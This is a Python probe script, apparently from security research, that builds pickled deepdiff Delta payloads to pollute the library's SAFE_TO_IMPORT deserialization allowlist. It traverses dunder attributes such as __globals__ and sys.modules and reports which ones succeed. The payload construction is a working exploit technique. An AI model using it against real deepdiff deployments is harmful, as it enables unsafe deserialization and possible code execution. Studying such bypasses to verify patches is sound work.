"""Runs INSIDE python:3.11-slim after `pip install deepdiff==8.6.0`.
For each candidate FUNC attribute at the gateway position, rebuild the exact
deepdiff Delta payload and check whether it reaches the module-global
SAFE_TO_IMPORT. Answers: does ANY canonical dunder work, or only the
patch-supplied ones (__repr__/__reduce__)?
"""
import pickle
from deepdiff import Delta
from deepdiff import serialization

# locate Opcode (same discovery the witness uses)
Opcode = None
for mod in ("deepdiff.helper", "deepdiff.delta", "deepdiff"):
    try:
        Opcode = getattr(__import__(mod, fromlist=["Opcode"]), "Opcode", None)
        if Opcode:
            break
    except Exception:
        pass
print("Opcode located:", Opcode)

CANONICAL = ["__class__", "__init__", "__globals__", "__base__", "__bases__",
             "__builtins__", "__subclasses__", "__dict__"]
PATCH_SUPPLIED = ["__repr__", "__reduce__"]
EXTRA_UNIVERSAL = ["__str__", "__hash__", "__eq__", "__ne__", "__sizeof__",
                   "__dir__", "__format__", "__getattribute__", "__reduce_ex__"]

def try_gateway(func_attr, glob_attr="__globals__"):
    sentinel = "PROBE_%s" % func_attr.strip("_")
    before = set(serialization.SAFE_TO_IMPORT)
    payload = pickle.dumps({
        "values_changed": {"root['tmp']": {"new_value": Opcode("", 0, 0, 0, 0)}},
        "set_item_added": {(("root", "GETATTR"), ("tmp", "GET"), (func_attr, "GETATTR"),
            (glob_attr, "GETATTR"), ("sys", "GET"), ("modules", "GETATTR"),
            ("deepdiff.serialization", "GET"), ("SAFE_TO_IMPORT", "GETATTR")): set([sentinel])}})
    try:
        {"tmp": "foobar"} + Delta(payload)
        ok = sentinel in serialization.SAFE_TO_IMPORT and sentinel not in before
        return ("SUCCESS" if ok else "no-pollute"), ""
    except Exception as e:
        return "blocked", "%s: %s" % (type(e).__name__, str(e)[:70])

print("\n=== FUNC-position gateway probe (glob=__globals__) ===")
rows = []
for group, cands in (("CANONICAL", CANONICAL), ("PATCH", PATCH_SUPPLIED),
                     ("EXTRA", EXTRA_UNIVERSAL)):
    for c in cands:
        verdict, detail = try_gateway(c)
        rows.append((group, c, verdict, detail))
        print("  [%-9s] %-20s -> %-10s %s" % (group, c, verdict, detail))

wins = [c for g, c, v, d in rows if v == "SUCCESS"]
canon_wins = [c for g, c, v, d in rows if v == "SUCCESS" and g == "CANONICAL"]
print("\n=== SUMMARY ===")
print("any gateway that SUCCEEDS :", wins)
print("CANONICAL gateways that SUCCEED :", canon_wins)
print("VERDICT:", "Delta REDUNDANT (canonical works)" if canon_wins
      else "Delta LOAD-BEARING (only patch-supplied/non-canonical works)")
